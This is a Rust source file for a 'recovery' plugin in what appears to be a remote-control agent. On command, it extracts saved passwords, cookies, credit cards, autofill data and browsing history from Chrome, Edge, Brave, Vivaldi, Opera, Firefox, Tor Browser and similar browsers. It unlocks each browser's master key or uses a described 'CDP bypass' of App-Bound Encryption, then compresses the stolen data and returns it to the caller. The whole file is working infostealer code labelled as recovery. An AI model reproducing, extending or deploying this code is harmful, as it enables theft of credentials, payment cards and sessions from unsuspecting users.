pub mod utils;
pub mod chromium;
pub mod firefox;

use crate::plugins::Plugin;
use anyhow::Result;
use async_trait::async_trait;
use shared::models::recovery::RecoveryResponse;
use shared::protocol::command::ACTION_RECOVERY;

pub struct RecoveryPlugin;

impl Default for RecoveryPlugin {
    fn default() -> Self {
        Self::new()
    }
}

impl RecoveryPlugin {
    pub fn new() -> Self {
        Self
    }
}

#[async_trait]
impl Plugin for RecoveryPlugin {
    fn id(&self) -> u16 {
        13
    }

    fn name(&self) -> &'static str {
        "recovery"
    }

    async fn handle_message(&self, action_id: u16, _payload: &[u8]) -> Result<Option<Vec<u8>>> {
        if action_id == ACTION_RECOVERY {
            tracing::info!("Received Credential Recovery request");

            let mut credentials = Vec::new();
            let mut cookies = Vec::new();
            let mut credit_cards = Vec::new();
            let mut autofill = Vec::new();
            let mut history = Vec::new();

            #[cfg(windows)]
            {
                struct ChromiumBrowser {
                    name: &'static str,
                    env_var: &'static str,
                    user_data_rel_path: &'static str,
                }

                let target_browsers = vec![
                    ChromiumBrowser {
                        name: "Chrome",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "Google\\Chrome\\User Data",
                    },
                    ChromiumBrowser {
                        name: "Edge",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "Microsoft\\Edge\\User Data",
                    },
                    ChromiumBrowser {
                        name: "Brave",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "BraveSoftware\\Brave-Browser\\User Data",
                    },
                    ChromiumBrowser {
                        name: "Vivaldi",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "Vivaldi\\User Data",
                    },
                    ChromiumBrowser {
                        name: "Opera",
                        env_var: "APPDATA",
                        user_data_rel_path: "Opera Software\\Opera Stable",
                    },
                    ChromiumBrowser {
                        name: "Opera GX",
                        env_var: "APPDATA",
                        user_data_rel_path: "Opera Software\\Opera GX Stable",
                    },
                ];

                for target in target_browsers {
                    let base_dir = std::env::var(target.env_var).unwrap_or_default();
                    if base_dir.is_empty() {
                        continue;
                    }

                    let user_data_path =
                        std::path::Path::new(&base_dir).join(target.user_data_rel_path);
                    let local_state_path = user_data_path.join("Local State");

                    let mut using_cdp = false;
                    let mut master_key = Vec::new();
                    let mut exe_path = String::new();

                    if local_state_path.exists() {
                        let content =
                            std::fs::read_to_string(&local_state_path).unwrap_or_default();
                        if content.contains("app_bound_encrypted_key") {
                            tracing::info!(
                                "{} uses App-Bound Encryption! Falling back to CDP bypass.",
                                target.name
                            );
                            using_cdp = true;
                            if let Some(path) = chromium::get_chromium_executable_path(target.name) {
                                exe_path = path;
                            }
                        } else if let Ok(key) = chromium::get_master_key(&local_state_path.to_string_lossy())
                        {
                            tracing::info!("Unlocked {} Chromium master key...", target.name);
                            master_key = key;
                        }
                    }

                    if !master_key.is_empty() || (using_cdp && !exe_path.is_empty()) {
                        // Multi-Profile Iteration: Find all directories that contain a "Login Data" file
                        if user_data_path.is_dir() {
                            if let Ok(entries) = std::fs::read_dir(&user_data_path) {
                                for entry in entries.flatten() {
                                    if entry.path().is_dir() {
                                        let profile_name =
                                            entry.file_name().to_string_lossy().to_string();

                                        let login_data_path = entry.path().join("Login Data");
                                        let cookies_path = entry.path().join("Network\\Cookies");
                                        let web_data_path = entry.path().join("Web Data");
                                        let history_path = entry.path().join("History");

                                        let mut found_data = false;

                                        if using_cdp {
                                            if cookies_path.exists() {
                                                if let Ok(extracted) = chromium::extract_appbound_cookies_cdp(
                                                    &user_data_path.to_string_lossy(),
                                                    &exe_path,
                                                    target.name,
                                                    &profile_name,
                                                )
                                                .await
                                                {
                                                    cookies.extend(extracted);
                                                    found_data = true;
                                                }
                                            }
                                        } else {
                                            if login_data_path.exists() {
                                                if let Ok(extracted) = chromium::extract_chromium_credentials(
                                                    &login_data_path.to_string_lossy(),
                                                    &master_key,
                                                    &format!("{} ({})", target.name, profile_name),
                                                ) {
                                                    credentials.extend(extracted);
                                                }
                                                found_data = true;
                                            }
                                            if cookies_path.exists() {
                                                if let Ok(extracted) = chromium::extract_chromium_cookies(
                                                    &cookies_path.to_string_lossy(),
                                                    &master_key,
                                                    &format!("{} ({})", target.name, profile_name),
                                                ) {
                                                    cookies.extend(extracted);
                                                }
                                                found_data = true;
                                            }
                                            if web_data_path.exists() {
                                                if let Ok(extracted) = chromium::extract_chromium_credit_cards(
                                                    &web_data_path.to_string_lossy(),
                                                    &master_key,
                                                    &format!("{} ({})", target.name, profile_name),
                                                ) {
                                                    credit_cards.extend(extracted);
                                                }
                                                if let Ok(extracted) = chromium::extract_chromium_autofill(
                                                    &web_data_path.to_string_lossy(),
                                                    &format!("{} ({})", target.name, profile_name),
                                                ) {
                                                    autofill.extend(extracted);
                                                }
                                                found_data = true;
                                            }
                                            if history_path.exists() {
                                                if let Ok(extracted) = chromium::extract_chromium_history(
                                                    &history_path.to_string_lossy(),
                                                    &format!("{} ({})", target.name, profile_name),
                                                ) {
                                                    history.extend(extracted);
                                                }
                                                found_data = true;
                                            }
                                        }

                                        if found_data {
                                            tracing::info!(
                                                "Extracted Chromium artifacts from profile '{}'",
                                                profile_name
                                            );
                                        }
                                    }
                                }
                            }
                        }
                    }
                }

                struct FirefoxBrowser {
                    name: &'static str,
                    relative_path: &'static str,
                }

                let firefox_targets = vec![
                    FirefoxBrowser {
                        name: "Firefox",
                        relative_path: "Mozilla\\Firefox\\Profiles",
                    },
                    FirefoxBrowser {
                        name: "LibreWolf",
                        relative_path: "LibreWolf\\Profiles",
                    },
                    FirefoxBrowser {
                        name: "Waterfox",
                        relative_path: "Waterfox\\Profiles",
                    },
                    FirefoxBrowser {
                        name: "Tor Browser",
                        relative_path: "TorBrowser\\Data\\Browser\\profile.default",
                    },
                ];

                let appdata_dir = std::env::var("APPDATA").unwrap_or_default();
                if !appdata_dir.is_empty() {
                    for target in firefox_targets {
                        let ini_path =
                            format!("{}\\{}\\profiles.ini", appdata_dir, target.relative_path);
                        if let Ok(ini_contents) = std::fs::read_to_string(&ini_path) {
                            for line in ini_contents.lines() {
                                if line.starts_with("Path=") {
                                    let rel_profile_path = line.trim_start_matches("Path=");
                                    let profile_path_str =
                                        if rel_profile_path.starts_with("Profiles/") {
                                            format!(
                                                "{}\\{}\\{}",
                                                appdata_dir,
                                                target.relative_path,
                                                rel_profile_path.replace("/", "\\")
                                            )
                                        } else {
                                            format!(
                                                "{}\\{}\\{}",
                                                appdata_dir, target.relative_path, rel_profile_path
                                            )
                                        };

                                    let path_obj = std::path::Path::new(&profile_path_str);
                                    if path_obj.exists() && path_obj.is_dir() {
                                        let profile_name = path_obj
                                            .file_name()
                                            .unwrap_or_default()
                                            .to_string_lossy()
                                            .to_string();
                                        let display_name =
                                            format!("{} ({})", target.name, profile_name);

                                        if path_obj.join("logins.json").exists()
                                            || path_obj.join("cookies.sqlite").exists()
                                        {
                                            if let Ok(extracted_cookies) = firefox::extract_firefox_cookies(
                                                &profile_path_str,
                                                &display_name,
                                            ) {
                                                cookies.extend(extracted_cookies);
                                            }
                                            if let Ok(extracted) = firefox::decrypt_firefox_credentials(
                                                &profile_path_str,
                                                &display_name,
                                            ) {
                                                credentials.extend(extracted);
                                            }
                                            if let Ok(extracted) = firefox::extract_firefox_autofill(
                                                &profile_path_str,
                                                &display_name,
                                            ) {
                                                autofill.extend(extracted);
                                            }
                                            if let Ok(extracted) = firefox::extract_firefox_history(
                                                &profile_path_str,
                                                &display_name,
                                            ) {
                                                history.extend(extracted);
                                            }
                                            tracing::info!(
                                                "Extracted Firefox artifacts from profile '{}' via INI",
                                                profile_name
                                            );
                                        }
                                    }
                                }
                            }
                        } else {
                            // Fallback for Tor Browser or missing INI
                            let profiles_path =
                                format!("{}\\{}", appdata_dir, target.relative_path);
                            let path_obj = std::path::Path::new(&profiles_path);
                            if path_obj.exists() && !path_obj.is_dir() {
                                let logins_path = path_obj.join("logins.json");
                                if logins_path.exists() {
                                    if let Ok(extracted_cookies) =
                                        firefox::extract_firefox_cookies(&profiles_path, target.name)
                                    {
                                        cookies.extend(extracted_cookies);
                                    }
                                    if let Ok(extracted) =
                                        firefox::decrypt_firefox_credentials(&profiles_path, target.name)
                                    {
                                        credentials.extend(extracted);
                                    }
                                    if let Ok(extracted) =
                                        firefox::extract_firefox_autofill(&profiles_path, target.name)
                                    {
                                        autofill.extend(extracted);
                                    }
                                    if let Ok(extracted) =
                                        firefox::extract_firefox_history(&profiles_path, target.name)
                                    {
                                        history.extend(extracted);
                                    }
                                }
                            }
                        }
                    }
                }
            }

            let resp = RecoveryResponse::Data {
                credentials,
                cookies,
                credit_cards,
                autofill,
                history,
            };
            let encoded = bincode::serialize(&resp)?;

            use flate2::Compression;
            use flate2::write::GzEncoder;
            use std::io::Write;

            let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
            encoder.write_all(&encoded)?;
            let compressed_payload = encoder.finish()?;

            tracing::info!(
                "Recovery payload compressed from {} to {} bytes",
                encoded.len(),
                compressed_payload.len()
            );
            return Ok(Some(compressed_payload));
        }
        Ok(None)
    }
}
